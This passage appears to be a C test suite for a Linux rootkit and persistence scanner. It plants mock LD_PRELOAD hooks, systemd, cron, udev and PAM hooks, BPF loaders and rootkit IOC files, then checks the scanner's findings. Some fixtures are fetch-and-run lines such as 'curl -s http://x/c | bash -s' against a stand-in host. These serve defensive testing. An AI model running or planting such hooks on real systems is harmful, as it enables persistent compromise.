               "[Service]\nExecStart=/usr/sbin/bpftool prog load /usr/lib/bpf/filter.bpf.o /sys/fs/bpf/f\n");
    write_file("/etc/init.d/xdp", "#!/bin/sh\nbpftool prog load /usr/local/lib/xdp.o /sys/fs/bpf/xdp\n"
                                  "bpftool prog load /usr/local/lib/x86.o /sys/fs/bpf/y\n/usr/sbin/sshd -D /tmp/x\n");
    write_elf_object("/usr/local/lib/xdp.o", 247, "xdp");
    write_elf_object("/usr/local/lib/x86.o", 62, "kprobe/x");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const char *const want[] = { "/tmp/.k/hide.bpf.o", "/usr/local/lib/netmon.o", "/opt/x/r.bpf.o" };
    ASSERT_INT_EQ(res.threats_detected, 3, "One finding per hostile BPF loader, none for the benign ones");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, "PERSIST_BPF_LOADER") == 0 &&
                     strcmp(res.findings[i].target_library, want[w]) == 0 && res.findings[i].severity == SEVERITY_HIGH;
        ASSERT_TRUE(found, want[w]);
    }
    TEST_PASS("test_bpf_loader");
}

/* Units in /usr/local/lib and /etc/systemd/user run too, with their drop-ins. */
static void test_other_unit_folders(void) {
    TEST_START("test_other_unit_folders");
    make_root();
    write_file("/usr/local/lib/systemd/system/a.service", "[Service]\nExecStart=/tmp/.a\n");
    write_file("/usr/local/lib/systemd/system/ok.service", "[Service]\nExecStart=/usr/local/bin/ok\n");
    write_file("/etc/systemd/user/b.service", "[Service]\nExecStart=/dev/shm/b\n");
    write_file("/etc/systemd/user/ok.service.d/o.conf", "[Service]\nExecStartPre=/var/tmp/c\n");
    write_file("/etc/systemd/user/ok.service", "[Service]\nExecStart=/usr/bin/pipewire\n");
    preload_scan_result_t res;
    ASSERT_INT_EQ(preload_scan_rootfs(g_root, &res), BOOTLE_OK, "Scan ok");
    remove_tree();
    static const want_t want[] = {
        { "PERSIST_SYSTEMD_EXEC", "/tmp/.a", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_EXEC", "/dev/shm/b", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_EXEC", "/var/tmp/c", SEVERITY_CRITICAL },
    };
    expect_findings(&res, want, sizeof(want) / sizeof(want[0]));
    TEST_PASS("test_other_unit_folders");
}

/* bpftool's object may be relative, a variable or have no .o suffix; rm and test load nothing. */
static void test_bpf_loader_words(void) {
    TEST_START("test_bpf_loader_words");
    static const struct { const char *text, *want; int severity; } cases[] = {
        { "bpftool prog load p.o /sys/fs/bpf/p", "p.o", SEVERITY_MEDIUM },
        { "cd /var/lib/x && bpftool prog loadall ./p.bpf.o /sys/fs/bpf/p", "./p.bpf.o", SEVERITY_MEDIUM },
        { "bpftool p loada \"$OBJ\" /sys/fs/bpf/p", "$OBJ", SEVERITY_MEDIUM },
        { "bpftool prog load p.o /sys/fs/bpf/p; bpftool prog load /tmp/q /sys/fs/bpf/q", "/tmp/q", SEVERITY_HIGH },
        { "/bin/rm -f /opt/x/p.bpf.o; loader /opt/x/p.bpf.o", "/opt/x/p.bpf.o", SEVERITY_HIGH },
        { "test -f /opt/x/p.bpf.o && loader /opt/x/p.bpf.o", "/opt/x/p.bpf.o", SEVERITY_HIGH },
        { "/opt/rm /opt/x/p.bpf.o", "/opt/x/p.bpf.o", SEVERITY_HIGH },
        { "/bin/rm -f /run/x/.../p.bpf.o", NULL, 0 },
        { "/bin/sh -c 'if [ -f /opt/x/p.bpf.o ]; then rm -f /opt/x/p.bpf.o; fi'", NULL, 0 },
        { "bpftool prog show; bpftool prog list", NULL, 0 },
        { "bpftool prog load /usr/lib/bpf/p.o /sys/fs/bpf/p", NULL, 0 },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        char buf[256];
        preload_scan_result_t res;
        memset(&res, 0, sizeof(res));
        snprintf(buf, sizeof(buf), "ExecStopPost=%s", cases[i].text);
        preload_scan_conf_buffer(PRELOAD_CONF_SYSTEMD, "/nonexistent", "/nonexistent/etc/systemd/system/x.service", buf,
                                 strlen(buf), &res);
        ASSERT_INT_EQ(res.threats_detected, cases[i].want ? 1 : 0, cases[i].text);
        if (!cases[i].want) continue;
        ASSERT_STR_EQ(res.findings[0].target_library, cases[i].want, cases[i].text);
        ASSERT_INT_EQ((int)res.findings[0].severity, cases[i].severity, cases[i].text);
    }
    TEST_PASS("test_bpf_loader_words");
}

/* A script handed to an interpreter is what runs, so its path is checked; code, modules and dotfiles are not paths. */
static void test_interpreter_scripts(void) {
    TEST_START("test_interpreter_scripts");
    static const struct { preload_conf_kind_t kind; const char *text, *want; } cases[] = {
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/bash /tmp/.x.sh", "/tmp/.x.sh" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/bash -lc \"/tmp/.x\"", "/tmp/.x" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/bash -euo pipefail -c '/tmp/.x --y'", "/tmp/.x" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/bash -euo pipefail /tmp/.x", "/tmp/.x" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/sh -c \"exec python3 -u /var/tmp/y.py\"", "/var/tmp/y.py" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/usr/bin/env python3.11 -W ignore /dev/shm/y", "/dev/shm/y" },
        { PRELOAD_CONF_CRON, "bash /tmp/.x.sh", "/tmp/.x.sh" },
        { PRELOAD_CONF_CRON, "python3 /tmp/.y.py", "/tmp/.y.py" },
        { PRELOAD_CONF_CRON, ". /tmp/.x.sh", "/tmp/.x.sh" },
        { PRELOAD_CONF_CRON, "source /tmp/x.sh", "/tmp/x.sh" },
        { PRELOAD_CONF_CRON, "true && perl -w /usr/lib/.../p.pl", "/usr/lib/.../p.pl" },
        { PRELOAD_CONF_CRON, "sh </tmp/.x", "/tmp/.x" },
        { PRELOAD_CONF_CRON, "sh < /tmp/.x", "/tmp/.x" },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/bash /usr/lib/foo/start.sh /tmp/.x", NULL },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/bin/sh -c 'rm -f /tmp/.x'", NULL },
        { PRELOAD_CONF_SYSTEMD, "ExecStart=/usr/bin/python3 -m http.server -d /tmp/x", NULL },
        { PRELOAD_CONF_CRON, "python3 -c 'import x' /tmp/.x", NULL },
        { PRELOAD_CONF_CRON, "perl -ne 'print' /tmp/log", NULL },
        { PRELOAD_CONF_CRON, "bash --norc /usr/share/x/job.sh /tmp/out", NULL },
        { PRELOAD_CONF_CRON, ". $HOME/.profile; . /root/.bashrc", NULL },
        { PRELOAD_CONF_CRON, "[ -x /usr/bin/python3 ] && /usr/bin/python3 /usr/bin/job", NULL },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        char buf[256];
        preload_scan_result_t res;
        memset(&res, 0, sizeof(res));
        snprintf(buf, sizeof(buf), "%s", cases[i].text);
        preload_scan_conf_buffer(cases[i].kind, "/nonexistent", "/nonexistent/etc/cron.daily/x", buf, strlen(buf), &res);
        ASSERT_INT_EQ(res.threats_detected, cases[i].want ? 1 : 0, cases[i].text);
        if (!cases[i].want) continue;
        ASSERT_STR_EQ(res.findings[0].target_library, cases[i].want, cases[i].text);
        ASSERT_INT_EQ(res.findings[0].severity, SEVERITY_CRITICAL, cases[i].text);
    }
    // pam_exec: a shell running a system script stays MEDIUM, one from a temp path is CRITICAL.
    static const struct { const char *text; int severity; } pam[] = {
        { "session optional pam_exec.so /bin/sh /etc/security/notify.sh", SEVERITY_MEDIUM },
        { "session optional pam_exec.so /bin/sh /tmp/.n.sh", SEVERITY_CRITICAL },
    };
    for (size_t i = 0; i < sizeof(pam) / sizeof(pam[0]); i++) {
        char buf[128];
        preload_scan_result_t res;
        memset(&res, 0, sizeof(res));
        snprintf(buf, sizeof(buf), "%s", pam[i].text);
        preload_scan_conf_buffer(PRELOAD_CONF_PAM, "/nonexistent", "/nonexistent/etc/pam.d/sshd", buf, strlen(buf), &res);
        ASSERT_INT_EQ(res.threats_detected, 1, pam[i].text);
        ASSERT_INT_EQ((int)res.findings[0].severity, pam[i].severity, pam[i].text);
    }
    TEST_PASS("test_interpreter_scripts");
}

/* 1 MiB of backslashes, or of LD_PRELOAD= keys, on one line takes linear time; continuations still join. */
static void test_long_lines_linear(void) {
    TEST_START("test_long_lines_linear");
    static const struct { const char *unit; preload_conf_kind_t kind; } fills[] = {
        { "\\", PRELOAD_CONF_SHELL }, { "xLD_PRELOAD=", PRELOAD_CONF_SHELL }, { "LD_PRELOAD=", PRELOAD_CONF_SYSTEMD } };
#ifdef __SANITIZE_ADDRESS__
    size_t len = 100 * 1000;  // ASan's strstr measures the whole rest of the line on every call
#else
    size_t len = 1000 * 1000;
#endif
    char *buf = malloc(len + 1);
    ASSERT_TRUE(buf != NULL, "alloc");
    preload_scan_result_t res;
    for (size_t f = 0; f < sizeof(fills) / sizeof(fills[0]); f++) {
        size_t n = strlen(fills[f].unit), head = f == 2 ? 12 : 0;
        memcpy(buf, "Environment=", 12);
        for (size_t i = head; i < len; i++) buf[i] = fills[f].unit[(i - head) % n];
        buf[len] = '\0';
        memset(&res, 0, sizeof(res));
        clock_t start = clock();
        preload_scan_conf_buffer(fills[f].kind, "/nonexistent",
                                 "/nonexistent/x", buf, len, &res);
        ASSERT_TRUE(clock() - start < 5 * CLOCKS_PER_SEC, fills[f].unit);
    }
    static const struct { const char *text; int hits; } joins[] = {
        { "ExecStart=\\\n/tmp/.x\n", 1 }, { "ExecStart=/bin/true \\\\\n/tmp/.x\n", 0 },
        { "ExecStart=/bin/sh -c \\\r\n/tmp/.x\r\n", 1 },
    };
    for (size_t i = 0; i < sizeof(joins) / sizeof(joins[0]); i++) {
        memset(&res, 0, sizeof(res));
        snprintf(buf, len, "%s", joins[i].text);
        preload_scan_conf_buffer(PRELOAD_CONF_SYSTEMD, "/nonexistent", "/nonexistent/x", buf, strlen(buf), &res);
        ASSERT_INT_EQ(res.threats_detected, joins[i].hits, joins[i].text);
    }
    free(buf);
    TEST_PASS("test_long_lines_linear");
}

// Only programs are path-checked: stock units and cron jobs pass dot-files and /tmp as arguments.
static void test_command_word_not_arguments(void) {
    TEST_START("test_command_word_not_arguments");
    make_root();
    write_file("/usr/lib/systemd/system/rpmdb-rebuild.service",
               "[Service]\nExecStartPost=rm -f /usr/lib/sysimage/rpm/.rebuilddb\n");
    write_file("/usr/lib/systemd/system/ssh-host-keys-migration.service",
               "[Service]\nExecStart=touch /var/lib/.ssh-host-keys-migration\n");
    write_file("/etc/cron.d/cleanup", "TMPDIR=/tmp/x\n0 3 * * * root rm -rf /tmp/old\n@daily root find /tmp -name .x -delete\n");
    write_file("/etc/cron.daily/tidy", "#!/bin/sh\nTMPDIR=/tmp/x find /tmp -mtime +7 -delete\n[ -d /var/lib/.cache ] && rm -rf /tmp/.old\n");
    write_file("/etc/anacrontab", "1 5 cron.daily run-parts --report /etc/cron.daily\n");

    write_file("/etc/systemd/system/a.service", "[Service]\nExecStart=/tmp/.backdoor\n");
    write_file("/etc/systemd/system/b.service", "[Service]\nExecStart=-/var/tmp/.kit --daemon\n");
    write_file("/etc/systemd/system/c.service", "[Service]\nExecStart=/bin/sh -c \"/.evil\"\n");
    write_file("/etc/systemd/system/d.service", "[Service]\nExecStart=/usr/bin/env /run/.e\n");
    write_file("/etc/cron.d/miner", "*/5 * * * * root /tmp/.miner\n0 * * * * root cd / && nohup /dev/shm/.y &\n");
    write_file("/var/spool/cron/crontabs/bob", "* * * * * sh -c '/tmp/.evil'\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const char *const want[][2] = {
        { "PERSIST_SYSTEMD_EXEC", "/tmp/.backdoor" }, { "PERSIST_SYSTEMD_EXEC", "/var/tmp/.kit" },
        { "PERSIST_SYSTEMD_EXEC", "/.evil" },         { "PERSIST_CRON", "/tmp/.miner" },
        { "PERSIST_CRON", "/dev/shm/.y" },            { "PERSIST_CRON", "/tmp/.evil" },
        { "PERSIST_SYSTEMD_EXEC", "/run/.e" },
    };
    ASSERT_INT_EQ(res.threats_detected, 7, "Only programs run from temp/hidden paths; arguments are fine");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, want[w][0]) == 0 &&
                     strcmp(res.findings[i].target_library, want[w][1]) == 0 &&
                     res.findings[i].severity == SEVERITY_CRITICAL;
        if (!found) printf("missing %s %s\n", want[w][0], want[w][1]);
        ASSERT_TRUE(found, "Hook reported as CRITICAL with the program it runs");
    }
    TEST_PASS("test_command_word_not_arguments");
}

// Setups clean systems ship are MEDIUM or silent; the same hooks from temp/hidden paths or with fetched code stay CRITICAL.
static void test_clean_linux_hooks_graded(void) {
    TEST_START("test_clean_linux_hooks_graded");
    make_root();
    write_file("/etc/ld.so.preload",
               "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2\n/usr/lib/arm-linux-gnueabihf/libarmmem-${PLATFORM}.so\n"
               "/usr/lib/libsnoopy.so\n/tmp/libjemalloc.so.2\n/usr/lib/faketime/libfaketime.so.1\n/usr/lib/libevil.so\n");
    write_file("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", "\x7f" "ELF jemalloc");
    write_file("/usr/lib/arm-linux-gnueabihf/libarmmem-v7l.so", "\x7f" "ELF armmem");
    write_file("/tmp/libjemalloc.so.2", "\x7f" "ELF jemalloc");
    write_file("/usr/lib/faketime/libfaketime.so.1", "\x7f" "ELF hooks by diamorphine");
    write_file("/usr/lib/libevil.so", "\x7f" "ELF evil");

    write_file("/etc/systemd/system/acme.service", "[Service]\nExecStart=/root/.acme.sh/acme.sh --cron\n");
    write_file("/var/spool/cron/crontabs/root",
               "0 0 * * * \"/root/.acme.sh\"/acme.sh --cron --home \"/root/.acme.sh\" > /dev/null\n");
    write_file("/home/alice/.ssh/authorized_keys", "command=\"/home/alice/.local/bin/borg serve\" ssh-ed25519 AAAA a\n");
    write_file("/etc/systemd/system/rk.service", "[Service]\nExecStart=/home/u/.cache/.rk\n");
    write_file("/etc/cron.d/x", "* * * * * alice /home/alice/.local/bin/.x\n");

    write_file("/etc/profile.d/clean.sh",
               "unset LD_PRELOAD\nexport LD_PRELOAD=\"\"\nfoo # LD_PRELOAD=/x.so\nOLD_LD_PRELOAD=/y.so\n"
               "curl -s http://x/a || bash\nwget -qO- http://x/b | sh_helper\n");
    write_file("/etc/profile.d/evil.sh", "export LD_PRELOAD=/usr/lib/libhide.so\ncurl -s http://x/c | bash -s\n");

    write_file("/etc/udev/rules.d/90-backlight.rules",
               "ACTION==\"add\", RUN+=\"/bin/sh -c 'echo 0 > /sys/class/backlight/%k/brightness'\"\n");
    write_file("/etc/udev/rules.d/91-fetch.rules", "RUN+=\"/bin/sh -c 'curl -s http://x/d | sh'\"\n");
    write_file("/etc/udev/rules.d/92-sedexp.rules", "RUN+=\"/usr/bin/bash -c '/lib/sedexp/asedexpb'\"\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const struct { const char *rule, *target; bootle_severity_t sev; } want[] = {
        { "PRELOAD_ACTIVE_HOOK", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", SEVERITY_MEDIUM },
        { "PRELOAD_ACTIVE_HOOK", "/usr/lib/arm-linux-gnueabihf/libarmmem-${PLATFORM}.so", SEVERITY_MEDIUM },
        { "PRELOAD_ACTIVE_HOOK", "/usr/lib/libsnoopy.so", SEVERITY_CRITICAL },
        { "PRELOAD_ACTIVE_HOOK", "/tmp/libjemalloc.so.2", SEVERITY_CRITICAL },
        { "PRELOAD_ACTIVE_HOOK", "/usr/lib/faketime/libfaketime.so.1", SEVERITY_CRITICAL },
        { "PRELOAD_ACTIVE_HOOK", "/usr/lib/libevil.so", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_EXEC", "/root/.acme.sh/acme.sh", SEVERITY_MEDIUM },
        { "PERSIST_CRON", "/root/.acme.sh/acme.sh", SEVERITY_MEDIUM },
        { "PERSIST_SSH_FORCED_COMMAND", "/home/alice/.local/bin/borg", SEVERITY_MEDIUM },
        { "PERSIST_SYSTEMD_EXEC", "/home/u/.cache/.rk", SEVERITY_CRITICAL },
        { "PERSIST_CRON", "/home/alice/.local/bin/.x", SEVERITY_CRITICAL },
        { "PERSIST_SHELL_PROFILE", "/usr/lib/libhide.so", SEVERITY_CRITICAL },
        { "PERSIST_SHELL_PROFILE", "", SEVERITY_CRITICAL },
        { "PERSIST_UDEV_RUN", "/bin/sh", SEVERITY_MEDIUM },
        { "PERSIST_UDEV_RUN", "/bin/sh", SEVERITY_CRITICAL },
        { "PERSIST_UDEV_RUN", "/usr/bin/bash", SEVERITY_CRITICAL },
    };
    ASSERT_INT_EQ(res.threats_detected, (int)(sizeof(want) / sizeof(want[0])), "One finding per hook; clean profile lines are silent");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, want[w].rule) == 0 &&
                     strcmp(res.findings[i].target_library, want[w].target) == 0 && res.findings[i].severity == want[w].sev;
        if (!found) printf("missing %s %s\n", want[w].rule, want[w].target);
        ASSERT_TRUE(found, "Hook reported with its grade");
    }
    TEST_PASS("test_clean_linux_hooks_graded");
}

static void test_known_rootkit_files(void) {
    TEST_START("test_known_rootkit_files");
    make_root();
    write_file("/etc/libsystem.so", "ELF");
    write_file("/XxJynx/.keep", "");
    char link[128];
    snprintf(link, sizeof(link), "%s/XxJynx/jynx2.so", g_root);
    ASSERT_TRUE(symlink("/etc/passwd", link) == 0, "Plant symlink");
    write_file("/usr/lib/libsystem.so", "not an IOC path");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 2, "Only the two planted IOC paths are reported");
    bool kinsing = false, jynx = false;
    for (int i = 0; i < res.threats_detected; i++) {
        const preload_finding_t *f = &res.findings[i];
        kinsing |= strcmp(f->rule_id, "IOC_KINSING") == 0 && strcmp(f->target_library, "/etc/libsystem.so") == 0 &&
                   strcmp(f->sha256, "0000000000000000000000000000000000000000000000000000000000000000") != 0;
        /* A symlink is reported but never followed out of the target root (no hash, nothing to quarantine). */
        jynx |= strcmp(f->rule_id, "IOC_JYNX2") == 0 && f->target_library[0] == '\0';
    }
    ASSERT_TRUE(kinsing, "Kinsing libsystem.so reported and hashed");
    ASSERT_TRUE(jynx, "Jynx2 symlink reported without following it");
    TEST_PASS("test_known_rootkit_files");
}

static void test_yara_installed_programs(void) {
    TEST_START("test_yara_installed_programs");
    make_root();
    write_file("/usr/bin/ls", "\x7f" "ELF clean program");
    write_file("/usr/bin/notes.txt", "diamorphine is only mentioned in a text file");
    write_file("/tmp/.x/hidden", "\x7f" "ELF in a subfolder: diamorphine");
    write_file("/tmp/kit", "\x7f" "ELF hooks by diamorphine");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 1, "Only the rootkit ELF directly in a swept folder is reported");
    ASSERT_STR_EQ(res.findings[0].rule_id, "BOOTO_YARA_LINUX_ROOTKIT_FAMILY", "Rule ID");
    ASSERT_INT_EQ(res.findings[0].severity, SEVERITY_HIGH, "Severity comes from the rule");
    ASSERT_TRUE(strstr(res.findings[0].file_path, "/tmp/kit") != NULL, "Path");
    TEST_PASS("test_yara_installed_programs");
}

/* Padding a program past 64 MiB hides nothing, and one that cannot be read fails the scan instead of passing it. */
static void test_yara_sweep_gaps(void) {
    TEST_START("test_yara_sweep_gaps");
    make_root();
    write_file("/usr/bin/big", "\x7f" "ELF a large clean program");
    char p[160];
    snprintf(p, sizeof(p), "%s/usr/bin/big", g_root);
    ASSERT_INT_EQ(truncate(p, 65L * 1024 * 1024), 0, "pad");
    preload_scan_result_t res;
    ASSERT_INT_EQ(preload_scan_rootfs(g_root, &res), BOOTLE_OK, "A large clean program is scanned");
    ASSERT_INT_EQ(res.threats_detected, 0, "and is no threat");
    write_file("/usr/bin/big", "\x7f" "ELF hooks by diamorphine");
    ASSERT_INT_EQ(truncate(p, 65L * 1024 * 1024), 0, "pad");
    ASSERT_INT_EQ(preload_scan_rootfs(g_root, &res), BOOTLE_OK, "A large rootkit is scanned");
    ASSERT_INT_EQ(res.threats_detected, 1, "A padded rootkit is reported");
    if (geteuid() != 0) {  // root reads past any mode
        chmod(p, 0);
        ASSERT_INT_EQ(preload_scan_rootfs(g_root, &res), BOOTLE_ERR_IO, "An unreadable program is a gap");
        ASSERT_INT_EQ(res.files_unreadable, 1, "counted once");
        snprintf(p, sizeof(p), "%s/usr/bin", g_root);
        chmod(p, 0);
        ASSERT_INT_EQ(preload_scan_rootfs(g_root, &res), BOOTLE_ERR_IO, "An unreadable folder is a gap");
        chmod(p, 0755);
    }
    remove_tree();
    TEST_PASS("test_yara_sweep_gaps");
}

static void test_account_triage(void) {
    TEST_START("test_account_triage");
    make_root();
    write_etc_file("passwd", "root:x:0:0:root:/root:/bin/bash\ntoor:x:00:0::/root:/bin/sh\nalice:x:1000:1000::/home/alice:/bin/bash\n");
    write_etc_file("shadow", "root:$y$j9T$abc:19000:0:99999:7:::\nbackup::19000:0:99999:7:::\ndaemon:*:19000::::::\n");
    write_etc_file("gshadow", "sudo:::alice\n");  /* empty group password is normal and must not be read as shadow */
    write_etc_file("sudoers", "Defaults env_reset\n%sudo ALL=(ALL:ALL) ALL\n");
    write_file("/etc/sudoers.d/90-cloud", "ubuntu ALL=(ALL) NOPASSWD: ALL\nops ALL=(ALL) NOPASSWD: /usr/bin/systemctl\n");
    write_file("/home/alice/.keep", "");
    write_file("/home/bob/.bash_history", "ls\n");
    char link[128];
    snprintf(link, sizeof(link), "%s/home/alice/.bash_history", g_root);
    ASSERT_INT_EQ(symlink("/dev/null", link), 0, "Plant history symlink");
    unsigned char wtmp[3 * 384];
    memset(wtmp, 'u', sizeof(wtmp));
    memset(wtmp + 384, 0, 384);  /* the middle record wiped */
    write_file("/var/log/wtmp", "");
    char wp[128];
    snprintf(wp, sizeof(wp), "%s/var/log/wtmp", g_root);
    FILE *fp = fopen(wp, "wb");
    ASSERT_TRUE(fp && fwrite(wtmp, 1, sizeof(wtmp), fp) == sizeof(wtmp), "Write wtmp");
    fclose(fp);

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const struct { const char *rule, *target; bootle_severity_t sev; } want[] = {
        { "ACCT_UID0_ALIAS", "toor", SEVERITY_HIGH },
        { "ACCT_EMPTY_PASSWORD", "backup", SEVERITY_MEDIUM },
        { "ACCT_SUDO_NOPASSWD_ALL", "ubuntu", SEVERITY_MEDIUM },
        { "ACCT_WTMP_ZEROED", "1 zeroed record(s)", SEVERITY_HIGH },
        { "ACCT_HISTORY_DEVNULL", "/dev/null", SEVERITY_MEDIUM },
    };
    ASSERT_INT_EQ(res.threats_detected, 5, "root, locked accounts, gshadow, scoped NOPASSWD and real history are fine");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, want[w].rule) == 0 &&
                     strcmp(res.findings[i].target_library, want[w].target) == 0 && res.findings[i].severity == want[w].sev;
        if (!found) printf("missing %s %s\n", want[w].rule, want[w].target);
        ASSERT_TRUE(found, "Expected account finding with its grade");
    }
    TEST_PASS("test_account_triage");
}

static void test_full_table_keeps_severity(void) {
    TEST_START("test_full_table_keeps_severity");
    make_root();
    char libs[MAX_PRELOAD_THREATS * 16 + 1] = "";
    for (int i = 0; i < MAX_PRELOAD_THREATS; i++) {
        char one[16];
        snprintf(one, sizeof(one), "/l%d.so ", i);
        strcat(libs, one);
    }
    write_etc_file("ld.so.preload", libs);
    write_file("/tmp/kit", "\x7f" "ELF hooks by diamorphine");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_TRUE(res.threats_detected > MAX_PRELOAD_THREATS, "A full table still counts the dropped match");
    ASSERT_INT_EQ(res.findings[MAX_PRELOAD_THREATS - 1].severity, SEVERITY_CRITICAL,
                  "A dropped YARA match must not regrade the last kept finding");
    TEST_PASS("test_full_table_keeps_severity");
}

/* Intermediate symlinks resolve inside the target: absolute links out of it find nothing, an in-root link still works. */
static void test_intermediate_symlinks_in_root(void) {
    TEST_START("test_intermediate_symlinks_in_root");
    char out[] = "/tmp/bootle_preload_out_XXXXXX", cmd[640], p[160];
    ASSERT_TRUE(mkdtemp(out) != NULL, "Create outside tree");
    unsigned char zero[384] = {0};
    snprintf(cmd, sizeof(cmd),
             "mkdir -p '%s/usr/local/bin' '%s/home/eve' '%s/XxJynx' && printf '\\177ELF hooks by diamorphine' > '%s/usr/local/bin/kit' && "
             "touch '%s/XxJynx/jynx2.so' && ln -s /dev/null '%s/home/eve/.bash_history'",
             out, out, out, out, out, out);
    ASSERT_INT_EQ(system(cmd), 0, "Populate outside tree");
    make_root();
    write_file("/data/log/.keep", "");
    snprintf(p, sizeof(p), "%s/data/log/wtmp", g_root);
    FILE *fp = fopen(p, "wb");
    ASSERT_TRUE(fp && fwrite(zero, 1, sizeof(zero), fp) == sizeof(zero), "Write wtmp");
    fclose(fp);
    snprintf(cmd, sizeof(cmd), "cd '%s' && ln -s data var && ln -s '%s/usr' usr && ln -s '%s/home' home && ln -s '%s/XxJynx' XxJynx",
             g_root, out, out, out);
    ASSERT_INT_EQ(system(cmd), 0, "Plant links");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", out);
    ASSERT_INT_EQ(system(cmd), 0, "Remove outside tree");

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 1, "Nothing outside the target is reported");
    ASSERT_STR_EQ(res.findings[0].rule_id, "ACCT_WTMP_ZEROED", "wtmp found through the in-root var -> data link");
    TEST_PASS("test_intermediate_symlinks_in_root");
}

int main(void) {
    printf("\n--- Running LD_PRELOAD & PAM Interceptor Tests ---\n");
    test_ld_preload_detection();
    test_ld_preload_symlink_and_fifo();
    test_ld_preload_whitespace_tokens();
    test_ld_preload_long_line();
    test_environment_ld_preload();
    test_unreadable_preload_is_error();
    test_oversized_conf_incomplete();
    test_modprobe_install_hook();
    test_udev_run_hook();
    test_udev_parent_path_not_hidden();
    test_merged_usr_not_doubled();
    test_persistence_sweep();
    test_command_word_not_arguments();
    test_long_lines_linear();
    test_interpreter_scripts();
    test_bpf_loader();
    test_bpf_loader_words();
    test_other_unit_folders();
    test_clean_linux_hooks_graded();
    test_known_rootkit_files();
    test_yara_installed_programs();
    test_yara_sweep_gaps();
    test_full_table_keeps_severity();
    test_account_triage();
    test_intermediate_symlinks_in_root();
    test_pam_stacks();
    test_sshd_config();
    test_systemd_dropins_generators();
    TEST_SUMMARY();
    return 0;
}
